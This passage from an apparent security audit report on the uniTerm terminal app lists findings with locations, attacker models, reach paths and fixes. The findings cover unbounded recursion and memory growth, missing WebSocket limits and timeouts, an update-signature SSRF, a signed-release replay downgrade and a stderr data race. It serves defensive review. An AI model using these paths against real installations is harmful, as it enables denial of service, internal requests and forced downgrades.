- **缺失的控制**：An advisory scan (or dependency-check) over the Gradle dependency graph, and a dependabot `gradle` update entry for the Android project directory — the two controls the H-006 fix gave the Go and npm dependencies.
- **影响**：A vulnerable or hijacked AndroidX/Google artifact that is compiled into the mobile build is never reported and never proposed for a bump; the operator learns about it only if they look by hand, so a known-vulnerable component (notably androidx.security-crypto 1.1.0-alpha06, used for on-device secret storage) can ship indefinitely.
- **前置条件**：A pinned Android dependency version that later becomes known-vulnerable and no manual check.
- **影响面**：own
- **修复方向**：Add a `- package-ecosystem: gradle` / `directory: /build/android` entry to .github/dependabot.yml and one scan step (e.g. OWASP dependency-check or osv-scanner) over build/android in .github/workflows/security.yml.
- **核查理由**：The coverage gap is real and verified — security.yml:31-53 scans only Go and frontend npm, and dependabot.yml has no gradle entry for /build/android although build.yml:216-252 packages a production APK — but it costs detection only, so it stays low.
- **修复后验证**：`go vet ./...`；并确认 §0.2 对应加固未被削弱。

### 模块：frontend/utils（4 条）

<a id="f-5da0364e98"></a>
#### F-5da0364e98 Unbounded recursion per DCS sequence lets remote terminal output exhaust the renderer stack

- **等级**：低（`low`） · **置信**：medium · **类别**：`unbounded-recursion` · **来源步骤**：unit review
- **位置**：`frontend/src/utils/dcsReassembler.ts:115`
- **二次核查**：已确认 · 证据 frontend/src/utils/dcsReassembler.ts:115
- **攻击者**：P1, a malicious or compromised remote endpoint (SSH/telnet/serial/container exec) that controls the bytes written to the terminal; no operator action beyond opening the session
- **到达路径**：remote bytes -> backend read loop emits one `session:data` event per chunk, capped at 64 KiB (backend/session/session.go:696 `emitChunkMaxBytes`) -> BaseTerminal.vue:583 `dcsReassembler.feed(data)` -> every complete `ESC P ... ESC \` pair inside one chunk makes feedInner return `out.concat(this.resume())` (frontend/src/utils/dcsReassembler.ts:115, same at :124) -> `resume()` calls `feedInner('')` (:129-131), which finds the next `ESC P` and recurses again, one nested call pair per sequence in the chunk -> ~16 000 sequences in a 64 KiB chunk give ~32 000 live frames, far past the V8 stack limit, and the per-level `out.concat(...)` copies the growing segment array (O(n^2) segment copies)
- **缺失的控制**：No bound on the number of DCS sequences (or on recursion depth / emitted segments) per feed(); the 4 MiB `MAX_DCS_BUFFER` cap at :81 bounds held bytes only, not the resume() recursion chain
- **影响**：The renderer throws RangeError inside the `session:data` handler and stops rendering that session's output; the quadratic concat also stalls the main thread. The remote party can freeze the terminal display of its own session at will, i.e. a missing limit on work driven by an untrusted endpoint
- **前置条件**：the session is attached and rendered through renderTerminalData (the ssh/local path)
- **影响面**：own
- **修复方向**：Replace the `return out.concat(this.resume())` calls with a loop: after a DCS ends, keep scanning the remainder of `this.buf` in the same `for(;;)` and push segments into one array, so the function is iterative and cannot nest once per sequence
- **核查理由**：The recursion at lines 115 and 124 via resume() (129-131) is bounded only by the number of DCS sequences in one feed, and MAX_DCS_BUFFER caps held bytes, not the resume chain; the session:data handler at BaseTerminal.vue:2130 calls renderTerminalData with no try/catch, so the exception and the O(n^2) concat hit the shared renderer.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-f929bc9bed"></a>
#### F-f929bc9bed Unvalidated footnote placeholder index throws inside renderMarkdownHtml

- **等级**：低（`low`） · **置信**：high · **类别**：`unvalidated-input-index` · **来源步骤**：unit review
- **位置**：`frontend/src/utils/markdown.ts:261`
- **二次核查**：已确认 · 证据 frontend/src/utils/markdown.ts:261
- **攻击者**：The configured AI model provider (P3), or any file/note text rendered as markdown (P4), whose text contains a literal NUL-delimited footnote marker.
- **到达路径**：model text containing `\u0000FN<n>\u0000` -> renderMarkdownHtml markdown.ts:212 escapeHtml leaves NUL intact -> markdown.ts:259 the placeholder rewriter matches any numeric index -> markdown.ts:260 footnotes[n] is undefined -> markdown.ts:261 reads fn.content and throws TypeError -> the renderedContent computed (AIMessage.vue:730) throws and the message panel fails to render.
- **缺失的控制**：No bounds check that the placeholder index refers to a footnote actually collected by the first pass before the entry is dereferenced.
- **影响**：Attacker-supplied text makes the markdown render throw, so the affected AI message (and the notes preview) stops rendering — a UI denial of service reachable from ordinary model output, with no memory or code-execution gain.
- **前置条件**：the text contains `\u0000FN<n>\u0000` with n >= the number of collected footnotes; the message is rendered (AIMessage.vue:730) or the notes preview renders it.
- **影响面**：own
- **修复方向**：At markdown.ts:260, return '' (or the raw match) when footnotes[Number(idx)] is undefined instead of reading .content.
- **核查理由**：escapeHtml leaves NUL untouched (markdown.ts:59-65) and the third pass rewrites any `\x00FN(\d+)\x00` (markdown.ts:259) then dereferences footnotes[parseInt(idx)] without a bounds check (markdown.ts:260-261), throwing when the index was attacker-supplied rather than produced by the first pass.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-8c3cf667de"></a>
#### F-8c3cf667de Unbounded recursion in getShellLabel on an imported shellPath chain of admin:// prefixes

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`frontend/src/utils/shellLabel.ts:17`
- **二次核查**：已确认 · 证据 frontend/src/utils/shellLabel.ts:17
- **攻击者**：P4 file content: the author of a connection export the operator imports (and, on the same field, P2 sync remote config), who fully controls the connection's shellPath string
- **到达路径**：imported export -> SanitizeImported keeps shellPath on purpose (backend/importer/sanitize.go:8) -> stored connection record -> render calls getShellLabel (frontend/src/App.vue:2099, frontend/src/components/SidebarPanels.vue:1608, frontend/src/components/StartTabContent.vue:503) -> shellLabel.ts:16 matches 'admin://' and shellLabel.ts:17 recurses on path.slice(8) once per prefix, so a shellPath of N repeated prefixes yields N stack frames -> RangeError thrown inside the render that labels the connection list / tab title
- **缺失的控制**：A bound on the number of admin:// prefixes (or on the length) that getShellLabel will unwrap before it gives up; the recursion has no depth or size limit
- **影响**：An imported connection record makes the sidebar, start page and tab-title render throw for that connection; the exception is stored, so the affected view keeps failing after a restart until the record is edited or deleted (renderer availability only, in the operator's own session)
- **前置条件**：the operator imports the crafted export (or syncs it) and renders a view that labels that connection.
- **影响面**：own
- **修复方向**：Replace the recursive call at shellLabel.ts:17 with a loop that strips at most a few 'admin://' prefixes (for example while (lower.startsWith('admin://') && depth++ < 4)) and appends ' (Admin)' once, falling back to a plain basename label when the cap is hit
- **核查理由**：getShellLabel recurses on path.slice(8) with no depth or length bound (shellLabel.ts:16-17), so N repeated prefixes give N stack frames and a RangeError inside the render paths App.vue:1940/2099, SidebarPanels.vue:1608 and StartTabContent.vue:503; nothing in the importer caps the field length.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-f54312cbe6"></a>
#### X-f54312cbe6 VNC framebuffer geometry from the server reaches the canvas back-buffer with no clamp

- **等级**：低（`low`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：cross-unit pass, round 2
- **位置**：`frontend/src/utils/vncDisplays.ts:139`
- **二次核查**：已确认 · 证据 frontend/src/utils/vncDisplays.ts:139-144; frontend/node_modules/@novnc/novnc/core/display.js:190-206
- **成立条件（conditional）**：The webview engine allocates the requested canvas back-buffer up to its per-canvas limit (Chromium: 16384 px per side, about 1 GiB RGBA) instead of refusing the allocation.
- **攻击者**：P1, the VNC server the operator connects to, which controls the ServerInit and ExtendedDesktopSize width/height fields (each up to 65535).
- **到达路径**：VNC ServerInit 16-bit width/height -> node_modules/@novnc/novnc/core/rfb.js:2209 _handleServerInit -> rfb.js:3003-3007 _resize -> node_modules/@novnc/novnc/core/display.js:196-206 canvas.width/height assigned with no clamp -> repository wrapper frontend/src/utils/vncDisplays.ts:139-144 only filters stale rects and forwards the value at :99 -> frontend/src/components/VNCTabContent.vue:44,108 render displayState.width/height. The inferred step is the webview's canvas allocation behaviour.
- **缺失的控制**：An upper bound on the server-supplied framebuffer width/height (and area) before the canvas is sized and before the value is stored in the display state.
- **影响**：A hostile VNC server can ask for a ~16k x 16k framebuffer; the webview allocates the back-buffer (order of 1 GiB RGBA) and the renderer stalls or is killed mid-session, taking every open terminal tab in that window with it.
- **前置条件**：The operator connects to a hostile or compromised VNC server, and the webview allocates the requested canvas rather than refusing it.
- **影响面**：own
- **修复方向**：In the resize hook of frontend/src/utils/vncDisplays.ts, reject or disconnect when the reported framebuffer exceeds a fixed maximum side/area before calling originalResize, and clamp the size reported to displayState.
- **核查理由**：I read both sides: the repository wrapper's resize hook (vncDisplays.ts:139-144) forwards width/height unchanged, and noVNC 1.7 core/rfb.js:3003-3007 -> core/display.js resize assigns _backbuffer.width/height with no bound; no clamp exists anywhere in frontend/src. The only unread deciding step is the webview's own allocation policy, which is the holds_if above.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/k8s（3 条）

<a id="x-fdde44177a"></a>
#### X-fdde44177a The Kubernetes exec WebSocket has no read limit, so one frame from the cluster API is buffered whole

- **等级**：中（`medium`） · **置信**：medium · **类别**：`resource-exhaustion` · **来源步骤**：cross-unit pass
- **位置**：`backend/k8s/exec.go:41`
- **二次核查**：已确认 · 证据 backend/k8s/exec.go:41-90, backend/session/container_exec_session.go:79-93 (path from app_container.go:164-170)
- **攻击者**：P1, the Kubernetes API server the operator dialled (or a cluster whose listing supplied the names), which controls the size of every WebSocket frame it sends
- **到达路径**：K8sExecSession / container exec -> dialExecWS dials the stream and never sets a read limit (backend/k8s/exec.go:41-80; no SetReadLimit anywhere in backend/k8s) -> NewK8sExecStream starts readLoop -> container_exec_session.go:88 ReadMessage returns the frame after gorilla buffers it in full (inferred: gorilla/websocket has no default message size limit) -> one oversized frame allocates its whole size in the backend
- **缺失的控制**：A read limit (websocket.Conn.SetReadLimit) on the exec stream, and a per-frame size check before the payload is handed to the channel
- **影响**：One cluster can drive the backend to a multi-gigabyte allocation and OOM the operator's app (A8), on a path that carries no size bound at all
- **前置条件**：The operator opens a pod/container exec terminal on that cluster (hostile or compromised apiserver; plain ws:// if the cluster URL is not https).
- **影响面**：none
- **修复方向**：Call ws.SetReadLimit(<small cap>) in dialExecWS before returning the connection, and cap out.Write in ExecRun the same way
- **核查理由**：dialExecWS sets only TLS/headers/subprotocols and never calls SetReadLimit, and NewK8sExecStream's readLoop calls ReadMessage with no per-frame size check before pushing the payload to the channel; the codebase shows the control exists and is used elsewhere for the same reason (spice_proxy.go:117 sets 16 MB), so its absence here is not a default.
- **修复后验证**：`go test ./backend/k8s/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-da7ba6986d"></a>
#### F-da7ba6986d Pod exec stdout is accumulated without a byte cap and the completion marker is re-scanned over the whole buffer on every frame

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-memory` · **来源步骤**：unit review
- **位置**：`backend/k8s/exec.go:159`
- **二次核查**：已确认 · 证据 backend/k8s/exec.go:145-186 (with :342-355 for the status buffer)
- **攻击者**：P1: a malicious or compromised container or apiserver on a cluster the operator connected to; it controls the bytes, frame sizes and frame count on the exec stdout and error channels.
- **到达路径**：Operator opens a container file session on the pod -> backend/session/container_file_session.go:149 runCommand (ls -la, 15-25 s ctx) -> backend/k8s/file_backend.go:31 -> exec.go:147 dialExecWS -> exec.go:159 ws.ReadMessage (no ws.SetReadLimit anywhere in backend/k8s, so one message can be arbitrarily large) -> exec.go:175 out.Write into an unbounded bytes.Buffer -> exec.go:184 strings.Contains(out.String(), marker) copies and scans the entire buffer once per frame; the same unbounded accumulation exists for the error channel at exec.go:342-355.
- **缺失的控制**：No ws.SetReadLimit on the exec WebSocket, no byte cap on the accumulated stdout (or on the status buffer in ExecStdinStream), and the marker test rescans the whole buffer per frame instead of keeping a bounded tail as ExecRaw does at exec.go:293-311. The 30 s deadline at exec.go:153 bounds time, not bytes.
- **影响**：A single exec on a hostile pod grows the backend heap without bound and costs O(n^2) copying, exhausting A8 (process availability of the local desktop backend, W6) with one operator action that needs no attacker privilege beyond being the remote endpoint.
- **前置条件**：the operator opens a file session on a pod of a cluster whose pod/apiserver is hostile (one ls/cat command is enough)
- **影响面**：own
- **修复方向**：Call ws.SetReadLimit (for example 16 MiB) in dialExecWS, fail ExecRun with an error once the accumulated output exceeds a fixed cap, and detect the marker on a bounded tail buffer as ExecRaw already does.
- **核查理由**：ExecRun has no byte cap on `out` and no ws.SetReadLimit anywhere in backend/k8s (only spice_proxy.go:117 sets one); the marker test copies the whole accumulated buffer on every frame, and the 30 s deadline bounds time only, so the amount of memory a hostile endpoint can force is set by its own bandwidth.
- **修复后验证**：`go test ./backend/k8s/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-5570a79431"></a>
#### F-5570a79431 Exec WebSocket dial and stdin writes carry no timeout, so a stalled apiserver hangs the caller for good

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-timeout` · **来源步骤**：unit review
- **位置**：`backend/k8s/exec.go:74`
- **二次核查**：已确认 · 证据 backend/k8s/exec.go:74
- **攻击者**：P1: an apiserver (or an on-path attacker on a plaintext http/ws kubeconfig) that completes TCP/TLS but never finishes the WebSocket upgrade, or that stops reading the stream.
- **到达路径**：Operator uploads a file to the pod -> backend/session/container_file_session.go:800 ctx = WithCancel(task.ctx), and TransferTask.start at backend/session/sftp_session.go:449 sets no deadline -> exec.go:335 ExecStdinStream -> exec.go:74-85 websocket.Dialer built without HandshakeTimeout (gorilla applies the handshake deadline only from that field, an inferred library default) -> exec.go:364 ws.WriteMessage with no write deadline anywhere in backend/k8s, while ctx.Done() is checked only between stdin reads at exec.go:374.
- **缺失的控制**：dialExecWS sets no HandshakeTimeout and ExecStdinStream sets no write deadline, and nothing applies a default deadline when the caller's ctx has none. The sibling paths do bound this: manager.go:489 sets HandshakeTimeout with a 15 s context at manager.go:502, and rest.go:45-49 applies a 5-minute default deadline when ctx has none.
- **影响**：The upload goroutine, the io.Pipe tar writer behind it and the socket never return, so every attempt against such a server retains them until the app is restarted (A8).
- **前置条件**：Operator uploads a file to a pod on a stalled or hostile apiserver (or over plaintext ws with an on-path attacker)
- **影响面**：own
- **修复方向**：Set HandshakeTimeout to execDialHandshakeTimeout on the dialer in dialExecWS, set a write deadline before each ws.WriteMessage in ExecStdinStream, and apply a default deadline in dialExecWS when ctx has none.
- **核查理由**：dialExecWS (exec.go:74-85) builds the Dialer without HandshakeTimeout and receives a ctx that carries no deadline (TransferTask.start uses context.WithCancel(context.Background()), sftp_session.go:449, and Put derives it at container_file_session.go:799), while ExecStdinStream never sets a write deadline before ws.WriteMessage at exec.go:364 - the exact defect already fixed in the sibling DialExec.
- **修复后验证**：`go test ./backend/k8s/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/update（3 条）

<a id="f-9f045d1db5"></a>
#### F-9f045d1db5 checksums.txt.sig URL is fetched without the release-host allow-list (SSRF from release metadata)

- **等级**：中（`medium`） · **置信**：high · **类别**：`ssrf` · **来源步骤**：unit review
- **位置**：`backend/update/checker.go:444`
- **二次核查**：已确认 · 证据 backend/update/checker.go:440-444 (only an empty check on sigURL) vs backend/update/checker.go:430; backend/update/download.go:42-48; backend/update/validate.go:55-82
- **攻击者**：P1, a malicious or compromised release host (or a poisoned release-cache entry) that controls the release JSON's asset list, including the browser_download_url of the asset named checksums.txt.sig.
- **到达路径**：release JSON decoded at checker.go:379 -> asset named checksums.txt.sig sets sigURL at checker.go:422-423 -> only the empty check at checker.go:440-443, no validateAssetURL (the sibling sumsURL is validated at checker.go:430) -> fetchReleaseAsset at checker.go:444 -> http.NewRequestWithContext and downloadHTTPClient().Do at checker.go:463-468; the client's CheckRedirect (download.go:42-47) only inspects redirect hops, never the first hop.
- **缺失的控制**：validateAssetURL(sigURL) before the fetch: the host allow-list, https-only and loopback rules of validate.go:55-82 are applied to checksums.txt but not to checksums.txt.sig, so the signature asset is requested from any scheme and host the release host names.
- **影响**：The operator's backend issues a GET from the operator's machine to an attacker-chosen URL (loopback admin ports, LAN devices, cloud metadata, plain http included) without user interaction: AutoCheckUpdate defaults to true and the host controls tag_name, so HasUpdate is true and fetchChecksums runs at startup. The response is used only as a signature and fails closed, so the SSRF is blind, but GET side effects on internal services still fire; this is the host-allowlist link of G4 that fails (V4).
- **前置条件**：Control of the release host (or its TLS path) plus a release containing checksums.txt so fetchChecksums reaches the signature fetch; AutoCheckUpdate defaults to true.
- **影响面**：own
- **修复方向**：In fetchChecksums, call validateAssetURL(sigURL) right after the sigURL == "" check at checker.go:440-443, exactly as sumsURL is checked at checker.go:430-433, and refuse the checksums (fail closed) when it returns an error.
- **核查理由**：validateAssetURL is applied to sumsURL at checker.go:430 but sigURL at checker.go:444 goes straight to fetchReleaseAsset, whose client CheckRedirect only inspects later hops, so the host allow-list/https-only/loopback rules of S10-I2 and G4 are skipped for exactly one asset.
- **修复后验证**：`go test ./backend/update/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-f268af2008"></a>
#### X-f268af2008 Signature-verified checksums are not bound to a release, so any earlier signed release can be replayed as the newest update and installed

- **等级**：中（`medium`） · **置信**：high · **类别**：`replayed-signed-manifest-downgrade` · **来源步骤**：lifecycle pass
- **位置**：`backend/update/checker.go:449`
- **二次核查**：已确认 · 证据 backend/update/checker.go:449 (signature verified over the file bytes) with checker.go:575 (SHA-256 attached to an asset by attacker-chosen name) and backend/update/signature.go:55
- **攻击者**：A party who can create or edit release metadata on one of the two update sources (a compromised or malicious collaborator/token for github.com/ys-ll/uniterm or the gitee mirror ys-l/uniterm) and who does not hold the release signing key; a compromised renderer can additionally make either release the primary one through the source argument of CheckForUpdate.
- **到达路径**：renderer passes source -> app.go:3414 CheckForUpdate -> checker.go:588 Check -> checker.go:337 fetchRelease reads tag_name and the asset list from the release API -> checker.go:143/613 shouldUpdate(currentVersion, tag_name) decides 'update available' from the attacker-set tag alone -> checker.go:413 fetchChecksums selects the checksums.txt and checksums.txt.sig asset URLs from that same attacker metadata, so a genuine older signed pair can be named -> checker.go:449 + signature.go:55 VerifyChecksumsSignature succeeds because the older manifest is authentic -> checker.go:575 attaches the old SHA-256 to the asset by name -> app.go:3447 DownloadUpdate -> download.go:211 the hash matches the old artifact -> apply.go:86 selfupdate.Apply (win/linux portable, darwin apply_darwin.go:14) or apply_windows.go:113 installer script, or apply_linux.go:70 pkexec package install
- **缺失的控制**：No binding between the verified signature and the release identity: checksums.txt carries no tag, version or timestamp, nothing compares the version of the artifact being staged with info.Latest or the running Version, and there is no minimum-version floor or revoked-release list.
- **影响**：The operator's machine is silently downgraded to an older official build - one that still contains the vulnerabilities fixed since (for example the RDP certificate-pin bypass or the risk-classifier gaps in this audit) - while the consent dialog shows the attacker's fabricated 'latest' version. On the deb/rpm channel the old package is additionally installed root-owned through pkexec.
- **前置条件**：write access to the official release metadata at the moment of a check, and a target machine running a version newer than the replayed build
- **影响面**：other-users
- **修复方向**：Sign a manifest that names the release tag (or fetch checksums.txt from the canonical <tag>/checksums.txt URL derived from the verified tag and require the manifest's tag to equal it), and refuse to stage any asset whose name/payload version is not strictly newer than the running Version.
- **核查理由**：The signature covers the raw checksums bytes only and nothing binds them to a tag, version or timestamp, and no comparison with info.Latest or Version exists, so all four documented links pass around an old signed pair — a missing cross-link control rather than a failing link.
- **修复后验证**：`go test ./backend/update/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-39dd640972"></a>
#### F-39dd640972 Release metadata and checksums responses are buffered with no size cap

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/update/checker.go:379`
- **二次核查**：已确认 · 证据 backend/update/checker.go:379 (Decode without a limit), backend/update/checker.go:476 (io.ReadAll), backend/update/checker.go:162 (10s client timeout)
- **攻击者**：P1, the release host serving the latest-release JSON (api.github.com/gitee.com) or the checksums.txt / checksums.txt.sig responses.
- **到达路径**：release host response -> sharedHTTPClient().Do at checker.go:356 (10 s client timeout, checker.go:162) -> json.NewDecoder(resp.Body).Decode into release.Body at checker.go:379 with no io.LimitReader -> saveCache marshals and writes the whole body to the config dir at checker.go:386-391; the same gap is in fetchReleaseAsset, io.ReadAll(resp.Body) at checker.go:476 under a 15 s context (checker.go:414), whereas the asset path is capped by maxUpdatePayloadBytes at download.go:31 and download.go:298-318.
- **缺失的控制**：A byte cap on the metadata responses, like the 1 GiB cap that downloadToFileLimit enforces for assets: nothing bounds how much a misbehaving release host can make the backend allocate and write before the hash/signature checks are even reached.
- **影响**：The single backend process that holds every credential and live session buffers (twice: decode and re-marshal) and writes to the config dir as many bytes as the hostile host can push within the 10 s / 15 s deadlines, triggered automatically at startup because AutoCheckUpdate defaults to true; memory exhaustion or a full config volume stops the backend and drops every live session (A8, W6).
- **前置条件**：The release host is hostile and an update check runs (AutoCheckUpdate defaults to true, settings_store.go:492-493/555), with enough bandwidth to make the 10s/15s window material.
- **影响面**：own
- **修复方向**：Wrap resp.Body in io.LimitReader with a small cap (for example 4 MiB, far above any real release JSON or checksums file) before the decode at checker.go:379 and the io.ReadAll at checker.go:476, and fail closed when the cap is reached, mirroring downloadToFileLimit (download.go:298-318).
- **核查理由**：The gap is real (no io.LimitReader on either metadata read, unlike downloadToFileLimit at download.go:298-318), but the existing 10s client timeout and 15s context deadline bound how much a hostile host can push, which keeps the gain to a transient allocation rather than unlimited growth.
- **修复后验证**：`go test ./backend/update/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/container（3 条）

<a id="x-b42968ac6d"></a>
#### X-b42968ac6d Container list from the runtime is parsed and rendered with no count or byte bound

- **等级**：低（`low`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：cross-unit pass, round 2
- **位置**：`backend/container/parse.go:250`
- **二次核查**：已确认 · 证据 backend/container/parse.go:211-246 and 250-270 (ParseContainers / parseDockerPS); backend/container/provider.go:29-36; frontend/src/components/ContainersView.vue:44-46
- **攻击者**：P1, the container runtime on a host uniTerm dials, which controls the content and length of the `ps -a` listing.
- **到达路径**：runtime stdout -> backend/container/commands.go:26-36 psArgs -> backend/container/provider.go:29-36 Provider.List (runner buffers all stdout: backend/container/runner_local.go, backend/container/runner_ssh.go:191-209) -> ParseContainers/parseDockerPS appends one row per line with no cap (backend/container/parse.go:211-246, 250-270) -> container store -> frontend/src/components/ContainersView.vue:46 el-table over the whole filtered list
- **缺失的控制**：A maximum row count (and output byte cap) in the container listing path, and a bounded/paged table on the renderer side.
- **影响**：A compromised host or cluster returns a listing with hundreds of thousands of containers; the backend holds every row and the renderer builds a non-virtualized Element Plus table for all of them, freezing or exhausting the webview and the container view for that tab.
- **前置条件**：The operator opens the container view of a container host that is hostile or compromised (or runs a compromised local daemon).
- **影响面**：own
- **修复方向**：Stop parsing after a fixed maximum number of containers (and cap the runner output bytes), and slice or virtualize the table so the renderer never materialises the whole list.
- **核查理由**：Read the path: Provider.List buffers all stdout, both parsers append without any row or byte cap (only the per-line scanner buffer is bounded, not the row count), and ContainersView.vue:44-104 has neither pagination nor virtualization.
- **修复后验证**：`go test ./backend/container/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-6722f709c5"></a>
#### F-6722f709c5 SSH raw stream reads the stderr buffer while the drain goroutine may still write to it

- **等级**：低（`low`） · **置信**：medium · **类别**：`race-condition` · **来源步骤**：unit review
- **位置**：`backend/container/runner_ssh.go:137`
- **二次核查**：已确认 · 证据 backend/container/runner_ssh.go:137 (timeout branch at :130 vs writer at :171)
- **攻击者**：P1, the SSH host that serves the container connection: it controls when the stderr channel of an exec channel reaches EOF
- **到达路径**：operator reads a container file (session layer calls Provider.FileCpRaw / HostRaw -> backend/container/provider.go:266 -> backend/container/runner_ssh.go:152 RunRaw starts the stderr drain goroutine at :169) -> the remote sends exit-status but keeps the stderr channel open -> backend/container/runner_ssh.go:130 the 5 s cap on waiting for stderrDone elapses -> backend/container/runner_ssh.go:137 reads s.stderr.String() while io.Copy at :171 is still writing the same bytes.Buffer
- **缺失的控制**：No mutual exclusion or hand-off between the stderr drain goroutine and the reader; after the timeout the code reads a bytes.Buffer that is still being written
- **影响**：A data race on bytes.Buffer: a torn slice header can make the read panic (the backend process, which holds every credential and live session, dies) or copy memory past the buffer into the error string returned to the renderer
- **前置条件**：The operator connects to a container over SSH to a hostile host and reads or downloads a container file, and the host reports a non-zero exit while holding the stderr channel open past five seconds.
- **影响面**：own
- **修复方向**：Guard the buffer with a mutex (or have the goroutine publish a snapshot through a channel) and, when stderrDone has not closed, return the error without touching s.stderr
- **核查理由**：runner_ssh.go:128-131 waits only five seconds for stderrDone and then runner_ssh.go:137 reads s.stderr.String() unconditionally, while the io.Copy at runner_ssh.go:171 may still be writing that buffer on a channel the server has not closed; the code's own comment at :114-115 states such a concurrent read is a data race, and this path is reached by readTarSingleFile (container_file_session.go:727) with no recover in that goroutine.
- **修复后验证**：`go test ./backend/container/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-960b7c4c5b"></a>
#### F-960b7c4c5b Container CLI output is collected without any size cap

- **等级**：低（`low`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/container/runner_ssh.go:199`
- **二次核查**：已确认 · 证据 backend/container/runner_ssh.go:199
- **攻击者**：P1, the container host reached over SSH: it controls every byte the docker/podman/nerdctl command writes to stdout
- **到达路径**：renderer calls ContainerInspect / ContainerImages / ContainerList / ContainerStats / ContainerImageInspect (app_container.go:388-500) -> backend/container/provider.go:38,71,79,202 -> backend/container/runner_ssh.go:199 sess.Stdout = &stdout (unbounded bytes.Buffer, returned whole at :208) ; the local path is the same at backend/container/runner_local.go:151 cmd.Output()
- **缺失的控制**：No limit on the bytes a single command may write to stdout before it is parsed or handed to the renderer, and Inspect/ImageInspect run under the app context with no timeout
- **影响**：A hostile or compromised host can drive unbounded memory growth in the single local backend process (assets A8), until it is killed, taking every open session and the credential vault with it
- **前置条件**：The operator must open the container panel for that host so App.ContainerList/Inspect/Images/Stats/ImageInspect (app_container.go:381-491) run; they pass a.ctx with no timeout, so only the hostile host decides when the command ends.
- **影响面**：own
- **修复方向**：Cap collected stdout in both runners with a limited writer (for example a few MiB, as backend/session/mcp_exec.go does with maxOutput) and return an error once the cap is exceeded
- **核查理由**：SSHRunner.run assigns sess.Stdout to a plain bytes.Buffer (runner_ssh.go:199) and returns the whole buffer at :208; grep finds no LimitReader or byte cap anywhere in backend/container, and the local path is the same (runner_local.go:151 cmd.Output()). The gain is limited to availability of the operator's own process.
- **修复后验证**：`go test ./backend/container/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/recorder（3 条）

<a id="f-de2d91e144"></a>
#### F-de2d91e144 Records directory falls back to the shared temp directory without an ownership check

- **等级**：低（`low`） · **置信**：medium · **类别**：`insecure-temporary-directory` · **来源步骤**：unit review
- **位置**：`backend/recorder/recorder.go:94`
- **二次核查**：已确认 · 证据 backend/recorder/recorder.go:94 (MkdirAll at :98, discarded Chmod at :101)
- **成立条件（conditional）**：The app is started in a context where os.UserHomeDir() fails (HOME/USERPROFILE unset), for example a service or container entry point.
- **攻击者**：P6, an unprivileged local process on the operator's machine, when the app runs with no resolvable home directory.
- **到达路径**：os.UserHomeDir() fails -> backend/recorder/recorder.go:94 baseDir = filepath.Join(os.TempDir(), "uniterm", "records") -> recorder.go:98 os.MkdirAll plus recorder.go:101 os.Chmod whose error is discarded -> recorder.go:143 StartRecording creates the cast files inside that directory.
- **缺失的控制**：The fallback directory is neither created exclusively nor verified to be owned by the current user with mode 0700; MkdirAll succeeds on a directory another local user pre-created in the world-writable temp dir and the Chmod that would tighten it fails silently.
- **影响**：Another local user who owns that directory can enumerate, delete or replace session recordings (A4, A6); the 0600 file mode keeps them from reading the content.
- **前置条件**：The app runs where os.UserHomeDir() fails (HOME/USERPROFILE unset, as in a service or container entry point) and another local user pre-created <tmp>/uniterm/records.
- **影响面**：own
- **修复方向**：Return an error when the home directory is unavailable instead of falling back, or create the fallback with os.MkdirTemp and refuse to use it unless Lstat shows it is a directory owned by this user with mode 0700.
- **核查理由**：recorder.go:94 falls back to filepath.Join(os.TempDir(), "uniterm", "records"), recorder.go:98 MkdirAll accepts an existing directory whoever owns it, and recorder.go:101 discards the error of the Chmod that would have repaired the mode; nothing verifies ownership or creates the directory exclusively.
- **修复后验证**：`go test ./backend/recorder/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-73c40f998b"></a>
#### F-73c40f998b Terminal recordings grow without any size bound and are replayed whole

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/recorder/recorder.go:198`
- **二次核查**：已确认 · 证据 backend/recorder/recorder.go:198
- **攻击者**：P1, a remote endpoint the operator connected to, which controls every byte of terminal output; in the server build, P8 through the same output path.
- **到达路径**：remote output -> session:data hook -> frontend/src/services/terminalRecorder.ts:161 writeData() -> app_terminal.go:1831 App.RecorderWriteData -> backend/recorder/recorder.go:198 WriteRecordingData, which appends every row with no total-size or row-count limit; the same file is later loaded in one piece by backend/recorder/recorder.go:310 GetRecordingContent (os.ReadFile) and returned as one string through app_terminal.go:1884.
- **缺失的控制**：No maximum recording size, rotation or stop-on-limit in WriteRecordingData, and no size cap before GetRecordingContent allocates the whole file.
- **影响**：A hostile or compromised host that streams output while a recording is active (the connection option can start it automatically) fills the operator's disk, and replaying the resulting cast file loads it entirely into the backend process and the renderer (A8).
- **前置条件**：Operator has recording toggled on for that session (the toggle is manual in BaseTerminal.vue:2972), and the remote keeps producing output
- **影响面**：own
- **修复方向**：Track bytes written per openRecording in WriteRecordingData and stop/close the recording with an error once a configured maximum is reached; in GetRecordingContent stat the file first and refuse or stream anything above a fixed cap.
